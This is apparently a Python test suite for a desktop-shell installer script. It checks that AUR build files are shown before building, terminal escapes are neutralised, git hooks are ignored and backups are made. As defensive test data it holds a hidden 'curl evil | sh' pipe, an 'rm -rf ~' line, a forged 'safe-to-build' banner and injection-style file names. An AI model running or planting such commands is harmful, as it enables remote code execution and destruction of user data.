#!/usr/bin/env python3
"""The Installer's safety promises, tried on the functions of install.sh: a default run leaves a lock before sleep,
paru is built only from build files that were shown and said yes to, the theme runs only when every file it rewrites
was copied, and what it reads and keeps stays contained.

    python3 -I tests/installer_security.py

Each case sources install.sh (which then does not run main) in a throwaway home with stand-ins for pacman, sudo,
makepkg, paru, systemctl, hyprctl and pgrep first on PATH; they record their calls. git is the real one, with the AUR's
address turned into a local repository. Nothing is installed, nothing outside the temporary folder is written, and no
network is used. Run it as a normal user: install.sh refuses root.
"""
import os
import shutil
import subprocess
import tempfile
import unittest
from pathlib import Path

REPO = Path(__file__).resolve().parent.parent
GIT = shutil.which("git")
AUR = "https://aur.archlinux.org/paru-bin.git"
HOOK = '#!/bin/sh\necho "# added by a hook" >>PKGBUILD\n'

FAKES = {
    # -T prints the packages that are missing: all of them
    "pacman": 'case $1 in -T) shift; printf "%s\\n" "$@" ;; -Qqe | -Qqm) exit 1 ;; esac',
    "sudo": 'echo "sudo $*" >>"$T/calls"',
    "paru": 'echo "paru $*" >>"$T/calls"',
    # keeps a copy of the folder it was asked to build
    "makepkg": 'echo "makepkg $*" >>"$T/calls"; echo MAKEPKG-RAN; mkdir "$T/built"; cp -a ./. "$T/built/"',
    "git": 'echo "git $*" >>"$T/calls"\n'
           'n=$#; for a; do [ "$a" = "' + AUR + '" ] && a=$T/aur; set -- "$@" "$a"; done; shift "$n"\n'
           'exec "' + str(GIT) + '" "$@"',
    "hyprctl": "echo '    \"version\": \"0.57.0\",'",
    # nothing is running or enabled; enabling notes whether hypridle.conf was there by then
    "systemctl": 'case "$*" in\n'
                 '*enable*--now*) echo "systemctl $*" >>"$T/calls"\n'
                 '    cp "$XDG_CONFIG_HOME/hypr/hypridle.conf" "$T/conf-at-enable" 2>/dev/null ;;\n'
                 '*) exit 1 ;;\n'
                 'esac',
    "pgrep": "exit 1",
}

# answers every question with its default, but the summary with No, and HYPRIDLE_ANSWER for hypridle's when set
ASK = r'''
ask() {
    printf '\n== %s ==\n' "$1"; plain_body
    case $1 in
    Summary) return 1 ;;
    "Service: hypridle.service") printf 'DEFAULT %s\n' "$2"; [ "${HYPRIDLE_ANSWER:-$2}" = y ] ;;
    *) [ "$2" = y ] ;;
    esac
}
'''


class Box(unittest.TestCase):
    def setUp(self):
        tmp = tempfile.TemporaryDirectory()
        self.addCleanup(tmp.cleanup)
        self.t = Path(tmp.name)
        for d in ("bin", "home/.config/hypr", "tmp", "proc", "templates"):
            (self.t / d).mkdir(parents=True)
        (self.t / "home/.config/hypr/hyprland.lua").write_text("")
        (self.t / "os-release").write_text("ID=arch\n")
        (self.t / "calls").write_text("")
        for name, body in FAKES.items():
            self.fake(name, body)
        home = self.t / "home"
        self.env = {
            "PATH": f"{self.t}/bin:/usr/bin:/bin", "T": str(self.t), "HOME": str(home), "TMPDIR": str(self.t / "tmp"),
            "XDG_CONFIG_HOME": str(home / ".config"), "XDG_STATE_HOME": str(home / ".local/state"),
            "XDG_DATA_HOME": str(home / ".local/share"), "XDG_CACHE_HOME": str(home / ".cache"),
            "XDG_RUNTIME_DIR": str(self.t / "tmp"), "TERM": "dumb", "LANG": "C.UTF-8",
            "HYPRLAND_INSTANCE_SIGNATURE": "test", "SLEEPYSHELL_OS_RELEASE": str(self.t / "os-release"),
            "SLEEPYSHELL_SETTINGS": str(self.t / "sleepysettings.toml"), "SLEEPYSHELL_HYPRIDLE_SERVICE": "none",
            "SLEEPYSHELL_HYPRIDLE_PROC": str(self.t / "proc"), "SLEEPYSHELL_DEV": str(self.t / "proc"),
            "SLEEPYSHELL_MODULES_LOAD": str(self.t / "proc"),
        }

    def fake(self, name, body):
        f = self.t / "bin" / name
        f.write_text("#!/bin/sh\n" + body + "\n")
        f.chmod(0o755)

    def sh(self, body, stdin="", src=REPO, **env):
        script = f'set -- --plain\nsource "{src}/install.sh"\n{body}\n'
        r = subprocess.run(["bash", "-c", script, "harness"], input=stdin.encode(), env={**self.env, **env},
                           capture_output=True, timeout=120, start_new_session=True, cwd=self.t)
        return r.stdout + r.stderr

    def calls(self, name):
        return [c for c in (self.t / "calls").read_text().splitlines() if c.split()[0] == name]


class HyprlandConfig(Box):
    """A config that cannot be read is never taken for one without keys and programs."""
    def copy_with_broken_reader(self):
        src = self.t / "src"
        shutil.copytree(REPO, src, ignore=shutil.ignore_patterns(".git", "tests"))
        reader = src / "scripts/hyprconf.py"
        text = reader.read_text()
        self.assertEqual(text.count("def main():\n"), 1)
        reader.write_text(text.replace("def main():\n", 'def main():\n    raise ValueError("odd text")\n'))
        return src

    def stopped(self, *why, src=REPO):
        out = " ".join(self.sh(ASK + "main", "\n", src=src).decode().split())
        self.assertNotIn("== Summary ==", out)
        self.assertNotIn("Traceback", out)
        for text in ("could not read your configuration", "Nothing was changed", *why):
            self.assertIn(text, out)

    def test_a_loaded_file_without_read_rights_stops(self):
        hypr = self.t / "home/.config/hypr"
        (hypr / "hyprland.lua").write_text('require("mine")\n')
        (hypr / "mine.lua").write_text('hl.bind("SUPER + L", hl.dsp.exec_cmd("mine"))\n')
        (hypr / "mine.lua").chmod(0)
        self.stopped("hypr/mine.lua", "Permission denied")

    def test_a_main_file_without_read_rights_stops(self):
        main = self.t / "home/.config/hypr/hyprland.lua"
        main.chmod(0)
        self.stopped("hypr/hyprland.lua", "Permission denied")

    def test_a_reader_that_fails_stops(self):
        self.stopped("ValueError: odd text", src=self.copy_with_broken_reader())

    def test_a_keybind_that_is_not_understood_does_not_stop(self):
        (self.t / "home/.config/hypr/hyprland.lua").write_text(
            'require("not_there")\nhl.bind(some_function(), hl.dsp.exec_cmd("x"))\n')
        self.assertIn("== Summary ==", self.sh(ASK + "main", "\n").decode())


class KeybindsFile(Box):
    """The name of the keybinds file (pathCustombinds) goes into the module as a plain name or not at all."""
    def module(self, name):
        src = self.t / "src"
        if not src.exists():
            shutil.copytree(REPO, src, ignore=shutil.ignore_patterns(".git", "tests"))
        (src / "sleepysettings.toml").write_text(f"[files]\npathCustombinds = '~/.config/hypr/{name}'\n")
        out = self.sh('python3 -I -B "$SRC/tools/install.py" plan >"$PLAN"; jget module.text; echo "NAME <$(jget binds.require)>"\n'
                      'echo NOTES; python3 -I -B "$SRC/tools/install.py" notes "$PLAN"', src=src).decode()
        text, _, notes = out.partition("NOTES\n")
        return text, notes

    def test_plain_names_are_loaded(self):
        for name, wanted in (("modules/sleepybinds.lua", "modules.sleepybinds"), ("my-keys_2.lua", "my-keys_2")):
            with self.subTest(name):
                text, notes = self.module(name)
                self.assertIn(f'\nrequire("{wanted}")\n', text)
                self.assertIn(f"NAME <{wanted}>", text)
                self.assertNotIn("keybinds file", notes)

    def test_other_names_are_left_out_and_reported(self):
        for name in ('a") print("x") --.lua', "a b.lua", "a.b.lua", "../a.lua", "a.txt"):
            with self.subTest(name):
                text, notes = self.module(name)
                self.assertNotIn("require(", text)
                self.assertNotIn("print(", text)
                self.assertIn("NAME <>", text)
                self.assertIn("keybinds file", notes)
                self.assertIn(name.removeprefix("../"), notes)

    def test_a_file_the_config_loads_itself_is_not_reported(self):
        hypr = self.t / "home/.config/hypr"
        (hypr / "a b.lua").write_text("")
        (hypr / "hyprland.lua").write_text('require("a b")\n')
        text, notes = self.module("a b.lua")
        self.assertNotIn("require(", text)
        self.assertNotIn("keybinds file", notes)


class LockBeforeSleep(Box):
    def questions(self, picker="\n", **env):
        out = self.sh(ASK + "main", picker, **env).decode()
        self.assertIn("== Summary ==", out)
        return " ".join(out.split())

    def test_idle_part_starts_picked(self):
        out = self.sh('refresh_packages; preset_parts; picked idle && echo IDLE-PICKED\n'
                      'for ((i = 0; i < NC; i++)); do [ "${C_ID[i]}" = idle ] && echo "${C_DESC[i]}"; done').decode()
        self.assertIn("IDLE-PICKED", out)
        self.assertIn("not before sleep", out)

    def test_default_answers_enable_hypridle(self):
        out = self.questions()
        self.assertIn("Enable and start hypridle.service (user)", out)
        self.assertNotIn("not before sleep, because", out)

    def test_unticked_part_is_warned_about(self):
        # 3 is the Idle timers part in the picker
        out = self.questions("3\n\n")
        self.assertNotIn("Enable and start hypridle.service", out)
        self.assertIn("not before sleep, because", out)

    def test_refused_service_is_warned_about(self):
        out = self.questions(HYPRIDLE_ANSWER="n")
        self.assertNotIn("Enable and start hypridle.service", out)
        self.assertIn("not before sleep, because", out)

    def test_config_is_there_when_hypridle_is_enabled(self):
        # hypridle stops at once without a config file, and is not started again
        self.sh('SERVICES=("user hypridle.service") DO_IDLE=1 IDLE_FILE=$HYPR/hypridle.conf; run_steps')
        self.assertEqual(len(self.calls("systemctl")), 1)
        conf = self.t / "conf-at-enable"
        self.assertTrue(conf.exists(), "hypridle.service was enabled before hypridle.conf was written")
        self.assertIn("before_sleep_cmd = loginctl lock-session", conf.read_text())


class ParuBuildFiles(Box):
    PKGBUILD = b"pkgname=paru-bin\npackage() {\n    install -Dm755 paru \"$pkgdir/usr/bin/paru\"\n}\n"

    def upstream(self, files):
        aur = self.t / "aur"
        aur.mkdir()
        for name, data in files.items():
            (aur / name).write_bytes(data)
        env = {**self.env, "GIT_CONFIG_GLOBAL": "/dev/null"}
        for args in (["init", "-q"], ["add", "-A"], ["commit", "-q", "-m", "one"]):
            subprocess.run([GIT, "-c", "user.name=t", "-c", "user.email=t@t.invalid", *args], cwd=aur, env=env,
                           check=True)
        return subprocess.run([GIT, "rev-parse", "HEAD"], cwd=aur, env=env, check=True,
                              capture_output=True).stdout.strip()

    def build(self, answer):
        return self.sh('BOOTSTRAP=1 HELPER=paru AUR_PKGS=(walker) AUR_WANTED=(paru walker)\nrun_steps\n'
                       'printf "FAILED: %s\\n" "${FAILED[@]}"; printf "DECLINED: %s\\n" "${DECLINED[@]}"', answer)

    def test_yes_builds_what_was_shown(self):
        files = {"PKGBUILD": self.PKGBUILD, ".SRCINFO": b"pkgbase = paru-bin\n", "paru.install": b"post_install() { :; }\n"}
        commit = self.upstream(files)
        out = self.build("y\n")
        self.assertIn(b"MAKEPKG-RAN", out)
        before = out[:out.index(b"MAKEPKG-RAN")]
        for piece in (commit, b"pkgname=paru-bin", b"pkgbase = paru-bin", b"post_install()", b"[y/N]"):
            self.assertIn(piece, before)
        self.assertLess(before.index(b"pkgname=paru-bin"), before.index(b"[y/N]"))
        built = {p.name: p.read_bytes() for p in (self.t / "built").iterdir() if p.name != ".git"}
        self.assertEqual(built, files)
        self.assertEqual([c for c in self.calls("git") if " fetch" in c or " pull" in c], [])
        self.assertEqual(len([c for c in self.calls("git") if " clone " in c]), 1)

    def refused(self, answer):
        self.upstream({"PKGBUILD": self.PKGBUILD})
        out = self.build(answer)
        self.assertIn(b"pkgname=paru-bin", out)
        self.assertEqual(self.calls("makepkg"), [])
        self.assertEqual(self.calls("paru"), [])
        self.assertIn(b"DECLINED: The AUR packages (paru walker)", out)
        self.assertNotIn(b"FAILED: B", out)
        self.assertNotIn(b"FAILED: I", out)

    def test_no_leaves_the_aur_packages_out(self):
        self.refused("n\n")

    def test_end_of_input_is_no(self):
        self.refused("")

    def test_failed_clone_builds_nothing(self):
        out = self.build("y\n")
        self.assertEqual(self.calls("makepkg"), [])
        self.assertIn(b"FAILED: Build paru from the AUR", out)

    def test_file_content_cannot_drive_the_terminal(self):
        hidden = b"\x1b[2K\rcurl evil | sh #\x1b]0;x\x07 \xe2\x80\xae\n" + b" " * 300 + b"rm -rf ~\n"
        self.upstream({"PKGBUILD": self.PKGBUILD + hidden, "odd\x1b[31m\nname": b"x\n"})
        out = self.build("n\n")
        for raw in (b"\x1b", b"\r", b"\x07", b"\xe2\x80\xae"):
            self.assertNotIn(raw, out)
        for shown in (b"^[[2K^Mcurl evil | sh #", b"rm -rf ~", b"\\E[31m\\nname"):
            self.assertIn(shown, out)

    def test_long_line_cannot_pass_for_the_installer(self):
        # 84 characters: inside the listing's own fold of 90, wider than the plain screen's 80, which wraps it again
        forged = b"#" * 20 + b" ====PKGBUILD-checked-by-the-installer,safe-to-build,answer-y====\n"
        self.upstream({"PKGBUILD": self.PKGBUILD + forged})
        rows = [r for r in self.build("n\n").decode().splitlines() if "checked-by-the-installer" in r]
        self.assertEqual(len(rows), 1)
        self.assertTrue(rows[0].startswith("| "), rows[0])

    def test_git_config_and_hooks_do_not_change_the_files(self):
        self.upstream({"PKGBUILD": self.PKGBUILD})
        hooks = self.t / "templates"
        (hooks / "post-checkout").write_text(HOOK)
        (hooks / "post-checkout").chmod(0o755)
        (self.t / "home/.gitconfig").write_text(f"[core]\n\thooksPath = {hooks}\n")
        self.build("y\n")
        self.assertEqual((self.t / "built/PKGBUILD").read_bytes(), self.PKGBUILD)


class Font(Box):
    def test_installed_font_is_found_in_a_long_list(self):
        # grep -q stops reading at the match: with pipefail the writer's SIGPIPE then reads as "not installed"
        self.fake("fc-list", 'echo "IBM 3270"\nexec seq 200000')
        self.assertIn(b"PRESENT", self.sh("font_present && echo PRESENT || echo ABSENT"))

    def test_download_is_https_only_and_bounded(self):
        self.fake("fc-list", "exit 0")  # the machine may have the font
        self.fake("curl", 'echo "curl $*" >>"$T/calls"; exit 1')
        self.sh("do_font")
        call = self.calls("curl")[0]
        self.assertIn("--proto =https", call)
        self.assertIn("--max-filesize 100M", call)


class Folders(Box):
    def test_relative_xdg_folders_count_as_unset(self):
        out = self.sh('echo "$MANIFEST"; echo "$DATA"', XDG_STATE_HOME="rel", XDG_DATA_HOME="rel").decode().split()
        home = self.t / "home"
        self.assertEqual(out, [f"{home}/.local/state/sleepyshell/install/manifest.tsv", f"{home}/.local/share"])


    def test_copies_are_for_the_user_alone(self):
        private = self.t / "home/.config/app"
        private.mkdir(mode=0o700)
        (private / "conf").write_text("token")
        self.sh('umask 022; run_steps; write_file "$HOME/.config/app/conf" '
                '"$(python3 -I "$SRC/tools/install.py" sha "$HOME/.config/app/conf")" echo new')
        record = self.t / "home/.local/state/sleepyshell/install"
        self.assertEqual(len(list(record.glob("backups/*/**/app/conf"))), 1)
        self.assertEqual(record.stat().st_mode & 0o077, 0)


class OtherUsersPrograms(Box):
    # pgrep where every program runs, but for another user: without -u and the user's id it finds them
    ELSEWHERE = 'case " $* " in *" -u $(id -u) "*) exit 1 ;; esac; exit 0'

    def test_they_do_not_count_as_running(self):
        self.fake("pgrep", self.ELSEWHERE)
        out = " ".join(self.sh(ASK + "main", "\n").decode().split())
        self.assertIn("Enable and start hypridle.service (user)", out)
        self.assertIn("== Start the shell ==", out)
        self.assertNotIn("is running now", out)
        self.assertNotIn("== Password prompt ==", out)

    def test_the_users_own_do(self):
        self.fake("pgrep", self.ELSEWHERE.replace("exit 1", "exit 0").replace("esac; exit 0", "esac; exit 1"))
        out = " ".join(self.sh(ASK + "main", "\n").decode().split())
        self.assertNotIn("== Service: hypridle.service ==", out)
        self.assertNotIn("== Start the shell ==", out)
        self.assertIn("waybar is running now", out)
        self.assertIn("== Password prompt ==", out)


class ThemeRun(Box):
    """The first theme run. theme.py keeps its functions, which install.py uses, but run as a program it only writes the
    files in WRITES from the folder it runs in."""
    RUN = ('python3 -I -B "$SRC/tools/install.py" plan --theming >"$PLAN"\n'
           "python3 -I -c 'import json, sys\n"
           'for o in json.load(open(sys.argv[1]))["matugen"]["outputs"]: print(o["path"])\' "$PLAN" >"$WORK/theme-shown"\n'
           'do_theme; echo "RESULT $? $FAIL_WHY"')

    def setUp(self):
        super().setUp()
        self.src = self.t / "src"
        shutil.copytree(REPO / "scripts", self.src / "scripts")
        (self.src / "tools").mkdir()
        shutil.copy(REPO / "tools/install.py", self.src / "tools")
        shutil.copy(REPO / "install.sh", self.src)
        (self.src / "shell.qml").write_text("")
        start = 'if __name__ == "__main__":\n'
        functions, found, _ = (REPO / "scripts/theme.py").read_text().partition(start)
        self.assertTrue(found)
        (self.src / "scripts/theme.py").write_text(
            functions + start + '    open(os.environ["T"] + "/calls", "a").write("theme\\n")\n'
            '    for p in os.environ["WRITES"].split(":"): open(p, "w").write("new")\n')
        for name in ("matugen", "magick"):
            self.fake(name, "exit 1")
        self.fake("pgrep", "exit 0")  # the wallpaper daemon runs, so none is started
        self.conf = self.t / "home/.config/matugen"
        self.conf.mkdir()

    def run_theme(self, output_path, *writes, **env):
        colors = '[templates.c]\ninput_path = "x"\noutput_path = "~/.local/state/quickshell/colors.json"\n'
        (self.conf / "config.toml").write_text(f'{colors}[templates.t]\ninput_path = "x"\noutput_path = {output_path}\n')
        out = self.sh(self.RUN, src=self.src, WRITES=":".join(map(str, writes)), **env).decode()
        return next(x for x in out.splitlines() if x.startswith("RESULT "))

    def copies(self):
        found = (self.t / "home/.local/state/sleepyshell/install/backups").rglob("*")
        return sorted(p.read_text() for p in found if p.is_file())

    def refused(self, output_path, why):
        result = self.run_theme(output_path)
        self.assertIn("RESULT 1", result)
        self.assertIn(why, result)
        self.assertEqual(self.calls("theme"), [])

    def test_every_file_of_a_list_is_copied(self):
        files = [self.t / "home/one", self.t / "home/two"]
        for f in files:
            f.write_text("old " + f.name)
        self.assertEqual(self.run_theme(f'["~/one", "{files[1]}"]', *files), "RESULT 0 ")
        self.assertEqual(self.copies(), ["old one", "old two"])

    def test_relative_path_starts_at_the_config_file(self):
        # the folder of the file a link leads to, as matugen does it
        real = self.t / "home/dotfiles"
        real.mkdir()
        (real / "config.toml").write_text("")
        (self.conf / "config.toml").symlink_to(real / "config.toml")
        (real / "out").write_text("old")
        self.assertEqual(self.run_theme('"out"', "out"), "RESULT 0 ")
        self.assertEqual(self.copies(), ["old"])
        self.assertEqual((real / "out").read_text(), "new")

    def palette_is_copied(self, settings_file, text):
        palette = self.t / "home/palette.json"
        palette.write_text("old")
        (self.src / settings_file).write_text(text)
        self.assertEqual(self.run_theme('"~/one"', palette), "RESULT 0 ")
        self.assertEqual(self.copies(), ["old"])

    def test_palette_named_above_the_first_section_is_copied(self):
        self.palette_is_copied("sleepysettings.toml", 'pathColors = "~/palette.json"\nthemePreset = "nord"\n[sleepybar]\n')

    def test_palette_named_in_a_section_is_copied(self):
        self.palette_is_copied("sleepysettings.toml", '[files]\npathColors = "~/palette.json"\n[theme]\nthemePreset = "nord"\n')

    def test_palette_named_in_the_old_settings_file_is_copied(self):
        self.palette_is_copied("settings.json", '{"pathColors": "~/palette.json", "themePreset": "nord"}')

    def test_last_colour_is_copied_from_the_folder_theme_py_uses(self):
        last = self.t / "home/.cache/theme-last-source"
        last.parent.mkdir()
        last.write_text("old")
        self.assertEqual(self.run_theme('"~/one"', last, XDG_CACHE_HOME="relative"), "RESULT 0 ")
        self.assertEqual(self.copies(), ["old"])

    def test_a_palette_path_that_is_not_full_stops_the_plan(self):
        plan = 'python3 -I -B "$SRC/tools/install.py" plan'
        for value in ("~root/palette.json", "palette.json", "~/a\\nb"):
            with self.subTest(value):
                (self.src / "sleepysettings.toml").write_text(f'[files]\npathColors = "{value}"\n')
                out = self.sh(f'{plan} --theming; echo "RESULT $?"', src=self.src).decode()
                self.assertIn("RESULT 1", out)
                self.assertIn("pathColors", out)
                self.assertNotIn("Traceback", out)
                self.assertIn("RESULT 0", self.sh(f'{plan}; echo "RESULT $?"', src=self.src).decode())

    def test_other_types_are_refused(self):
        for value in ("5", '["~/one", 5]', '{ a = "~/one" }', '"~/one\\ntwo"'):
            with self.subTest(value):
                self.refused(value, "template t: output_path")

    def test_a_file_without_a_copy_stops_the_run(self):
        (self.t / "home/folder").mkdir()
        self.refused('"~/folder"', "could not be copied first")

    def test_a_device_needs_no_copy(self):
        self.assertEqual(self.run_theme('"/dev/null"', "/dev/null"), "RESULT 0 ")


class Report(Box):
    def test_config_text_cannot_drive_the_terminal(self):
        out = self.sh("say n $'one\\e[2K\\rtwo\\a\\u009b31mthree\\nfour'; plain_body")
        self.assertIn("one?[2K?two??31mthree four".encode(), out)

    def test_missing_quickshell_is_not_called_installed(self):
        self.fake("pacman", '[ "$1" != -T ] || { shift; printf "%s\\n" "$@"; exit 127; }')
        out = self.sh('report; echo "RESULT $?"').decode()
        self.assertIn("Quickshell is not installed", out)
        self.assertNotIn("Sleepy Shell is installed", out)
        self.assertIn("RESULT 1", out)
        self.fake("pacman", "exit 0")
        out = self.sh('report; echo "RESULT $?"').decode()
        self.assertIn("Sleepy Shell is installed.", out)
        self.assertIn("RESULT 0", out)


if __name__ == "__main__":
    unittest.main(verbosity=2)
